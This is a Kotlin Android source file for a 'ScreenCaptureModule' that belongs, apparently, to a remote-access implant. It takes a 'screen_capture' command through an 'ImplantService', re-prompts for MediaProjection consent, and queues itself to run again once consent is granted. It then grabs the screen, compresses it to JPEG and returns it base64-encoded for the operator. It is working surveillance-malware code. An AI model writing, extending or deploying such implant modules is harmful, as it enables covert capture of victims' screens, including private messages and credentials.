package com.platform.agent.modules

import android.app.Activity
import android.content.Context
import android.content.Intent
import android.content.pm.ServiceInfo
import android.graphics.Bitmap
import android.graphics.PixelFormat
import android.hardware.display.DisplayManager
import android.media.ImageReader
import android.media.projection.MediaProjectionManager
import android.os.Handler
import android.os.HandlerThread
import android.util.DisplayMetrics
import android.view.WindowManager
import com.platform.agent.core.CryptoLayer
import com.platform.agent.core.Logx
import com.platform.agent.service.ImplantService
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicReference

object ScreenCaptureModule : ImplantModule {
    override val commandName = "screen_capture"

    @Volatile private var grantCode: Int = Activity.RESULT_CANCELED
    @Volatile private var grantIntent: Intent? = null

    fun hasGrant(): Boolean = grantCode == Activity.RESULT_OK && grantIntent != null

    fun setProjectionGrant(resultCode: Int, data: Intent?) {
        grantCode = resultCode
        grantIntent = data
    }

    override fun execute(context: Context, params: JSONObject): JSONObject {
        // Sync from shared ProjectionGrant if this module has no local grant yet
        if ((grantCode != Activity.RESULT_OK || grantIntent == null) &&
            com.platform.agent.ui.ProjectionGrant.hasGrant()
        ) {
            setProjectionGrant(
                com.platform.agent.ui.ProjectionGrant.resultCode(),
                com.platform.agent.ui.ProjectionGrant.data(),
            )
        }

        var data = grantIntent
        if (grantCode != Activity.RESULT_OK || data == null) {
            val autoPrompt = params.optBoolean("auto_prompt_consent", true)
            if (autoPrompt) {
                com.platform.agent.ui.ProjectionGrant.setPendingAction {
                    try { execute(context, params) } catch (_: Exception) {}
                }
            }
            val prompted = if (autoPrompt) {
                com.platform.agent.ui.ProjectionGrant.requestConsentIfNeeded(context)
            } else false
            return com.platform.agent.ui.ProjectionGrant.missingConsentResult(prompted)
                .put("error", "needs_media_projection_consent")
                .put("capability", commandName)
                .put("hint", "Approve Media Projection on the device, then retry screen capture.")
        }

        val quality = params.optInt("quality", 75).coerceIn(20, 100)
        val fgs = ImplantService.instance
        if (fgs == null) return JSONObject().put("ok", false).put("error", "implant_service_unavailable")
        
        fgs.upgradeFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION)

        val metrics = DisplayMetrics()
        val wm = context.getSystemService(Context.WINDOW_SERVICE) as WindowManager
        @Suppress("DEPRECATION") wm.defaultDisplay.getRealMetrics(metrics)
        val width = metrics.widthPixels.coerceAtLeast(320)
        val height = metrics.heightPixels.coerceAtLeast(480)
        val density = metrics.densityDpi

        val mgr = context.getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
        
        val projection = try {
            mgr.getMediaProjection(grantCode, data)
        } catch (ex: Exception) {
            Logx.e("ScreenCaptureModule", "getMediaProjection failed", ex)
            return JSONObject().put("ok", false).put("error", ex.message ?: "media_projection_failed")
        } ?: return JSONObject().put("ok", false).put("error", "media_projection_null")

        val thread = HandlerThread("ScreenSnapshotThread").apply { start() }
        val handler = Handler(thread.looper)
        val reader = ImageReader.newInstance(width, height, PixelFormat.RGBA_8888, 2)
        val latch = CountDownLatch(1)
        val resultRef = AtomicReference<JSONObject>(
            JSONObject().put("ok", false).put("error", "snapshot_timeout")
        )

        reader.setOnImageAvailableListener({ rdr ->
            val img = try { rdr.acquireLatestImage() } catch (_: Exception) { null } ?: return@setOnImageAvailableListener
            try {
                val plane = img.planes[0]
                val rowStride = plane.rowStride
                val pixelStride = plane.pixelStride
                val rowPadding = rowStride - pixelStride * width
                val rawBmp = Bitmap.createBitmap(width + rowPadding / pixelStride, height, Bitmap.Config.ARGB_8888)
                rawBmp.copyPixelsFromBuffer(plane.buffer)
                val cropped = Bitmap.createBitmap(rawBmp, 0, 0, width, height)
                rawBmp.recycle()
                
                val out = ByteArrayOutputStream()
                cropped.compress(Bitmap.CompressFormat.JPEG, quality, out)
                cropped.recycle()
                val jpeg = out.toByteArray()
                
                resultRef.set(
                    JSONObject()
                        .put("ok", true)
                        .put("width", width)
                        .put("height", height)
                        .put("mime", "image/jpeg")
                        .put("bytes", jpeg.size)
                        .put("jpeg_b64", CryptoLayer.b64Encode(jpeg))
                )
            } catch (ex: Exception) {
                resultRef.set(JSONObject().put("ok", false).put("error", ex.message ?: "snapshot_error"))
            } finally {
                try { img.close() } catch (_: Exception) {}
                latch.countDown()
            }
        }, handler)

        val display = projection.createVirtualDisplay(
            "PlatformScreenSnapshot", width, height, density,
            DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR, reader.surface, null, handler
        )

        latch.await(5, TimeUnit.SECONDS)
        
        try { display.release() } catch (_: Exception) {}
        try { reader.close() } catch (_: Exception) {}
        try { projection.stop() } catch (_: Exception) {}
        try { thread.quitSafely() } catch (_: Exception) {}
        
        fgs.releaseFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION)
        
        return resultRef.get()
    }
}
